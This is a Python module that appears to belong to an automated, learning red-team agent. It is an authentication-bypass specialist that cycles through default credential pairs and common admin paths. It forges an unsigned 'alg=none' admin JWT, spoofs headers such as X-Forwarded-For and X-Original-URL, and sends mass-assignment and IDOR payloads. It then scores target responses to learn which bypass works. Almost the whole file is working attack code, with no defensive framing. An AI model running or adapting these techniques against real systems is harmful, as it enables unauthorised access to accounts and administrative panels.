"""ARES - Authentication Bypass Specialist
Finds ways past login pages: default credentials, JWT manipulation,
parameter pollution, forced browsing, IDOR, and session fixation.

State space: ~120 states (4 dimensions)
Action space: 12 techniques
"""

from __future__ import annotations
import base64
import json

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)


class AuthSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'auth'
    SPECIALIST_NAME = 'Authentication Bypass'
    ATTACK_CLASS = 'auth_bypass'

    AVAILABLE_ACTIONS = [
        'default_creds',       # admin:admin, root:root, etc.
        'credential_stuff',    # try known leaked creds
        'jwt_none_alg',        # JWT with alg=none
        'jwt_key_confusion',   # RS256 -> HS256 with public key
        'parameter_pollution',  # duplicate params to bypass checks
        'forced_browsing',     # access admin pages directly
        'idor_probe',          # change user/object IDs
        'session_fixation',    # force known session ID
        'cookie_manipulation', # modify auth cookies
        'header_auth_bypass',  # X-Forwarded-For, X-Original-URL
        'mass_assignment',     # add role=admin to registration
        'registration_abuse',  # register as admin via param injection
    ]

    SEED_PAYLOADS = [
        'admin:admin', 'admin:password', 'root:root',
        'admin:123456', 'test:test', 'admin:',
    ]

    DEFAULT_CREDS = [
        ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'),
        ('root', 'root'), ('root', 'toor'), ('admin', ''),
        ('user', 'user'), ('test', 'test'), ('guest', 'guest'),
        ('admin', 'admin123'), ('administrator', 'administrator'),
        ('admin', 'changeme'), ('admin', 'letmein'),
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'default_creds': 'admin:admin',
        'credential_stuff': '',
        'jwt_none_alg': '',  # Built dynamically
        'jwt_key_confusion': '',
        'parameter_pollution': 'role=admin&role=user',
        'forced_browsing': '/admin',
        'idor_probe': 'id=1',
        'session_fixation': 'PHPSESSID=controlled_session_id',
        'cookie_manipulation': 'admin=1; role=admin',
        'header_auth_bypass': 'X-Forwarded-For: 127.0.0.1',
        'mass_assignment': 'username=newadmin&password=pass&role=admin&is_admin=1',
        'registration_abuse': 'username=admin2&password=pass&admin=true',
    }

    ADMIN_PATHS = [
        '/admin', '/admin/', '/administrator', '/admin/dashboard',
        '/wp-admin', '/manage', '/panel', '/admin.php',
        '/dashboard', '/cpanel', '/admin/index.php',
        '/_admin', '/backend', '/admin/login',
    ]

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        auth_type = self.specialty_knowledge.get('auth_type', 'unk')
        has_session = 'yes' if self.specialty_knowledge.get('session_token') else 'no'
        login_found = 'yes' if self.specialty_knowledge.get('login_page') else 'no'
        resp = self._last_response_type()
        return f'a{auth_type}_s{has_session}_l{login_found}_r{resp}'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'auth'
        if last.fitness_score >= 0.5: return 'partial'
        if last.fitness_score >= 0.2: return 'blk'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, 'admin:admin')

        if technique == 'default_creds':
            # Cycle through default creds
            idx = len(self.attack_history) % len(self.DEFAULT_CREDS)
            user, pwd = self.DEFAULT_CREDS[idx]
            base = f'{user}:{pwd}'

        elif technique == 'jwt_none_alg':
            # Build JWT with alg=none
            header = base64.urlsafe_b64encode(json.dumps(
                {"alg": "none", "typ": "JWT"}).encode()).decode().rstrip('=')
            payload_data = base64.urlsafe_b64encode(json.dumps(
                {"sub": "admin", "role": "admin", "iat": 1700000000}).encode()).decode().rstrip('=')
            base = f'{header}.{payload_data}.'

        elif technique == 'forced_browsing':
            idx = len(self.attack_history) % len(self.ADMIN_PATHS)
            base = self.ADMIN_PATHS[idx]

        elif technique == 'idor_probe':
            base = f'id={len(self.attack_history) % 20 + 1}'

        elif technique == 'header_auth_bypass':
            headers = [
                'X-Forwarded-For: 127.0.0.1',
                'X-Original-URL: /admin',
                'X-Rewrite-URL: /admin',
                'X-Custom-IP-Authorization: 127.0.0.1',
            ]
            base = headers[len(self.attack_history) % len(headers)]

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        return Payload(
            type='auth', technique=technique, raw=base,
            target=ctx.target,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        headers = response.get('headers', {})
        result = SpecialistResult()

        # Authenticated access indicators
        if any(w in body.lower() for w in ['dashboard', 'welcome admin', 'logged in',
                                             'admin panel', 'manage', 'settings']):
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # Session token obtained
        set_cookie = str(headers.get('set-cookie', ''))
        if set_cookie and any(w in set_cookie.lower() for w in ['session', 'token', 'auth', 'jwt']):
            result.fitness_score = 0.7
            result.reward = 5.0
            result.learned_facts['session_token'] = set_cookie[:100]
            return result

        # Redirect to admin (302 to dashboard)
        if status in (301, 302, 303) and 'location' in headers:
            loc = headers.get('location', '').lower()
            if any(w in loc for w in ['admin', 'dashboard', 'panel', 'home']):
                result.fitness_score = 0.8
                result.reward = 6.0
                result.success = True
                return result

        # Login page found
        if any(w in body.lower() for w in ['login', 'sign in', 'username', 'password']):
            result.fitness_score = 0.3
            result.reward = 0.5
            result.learned_facts['login_page'] = True
            if 'jwt' in body.lower() or 'bearer' in body.lower():
                result.learned_facts['auth_type'] = 'jwt'
            elif 'session' in body.lower() or 'cookie' in body.lower():
                result.learned_facts['auth_type'] = 'session'

        # 401/403 - auth required
        if status in (401, 403):
            result.fitness_score = 0.2
            result.reward = -0.5
            if 'www-authenticate' in headers:
                result.learned_facts['auth_type'] = 'basic'

        if result.fitness_score == 0:
            result.reward = -1.0

        return result
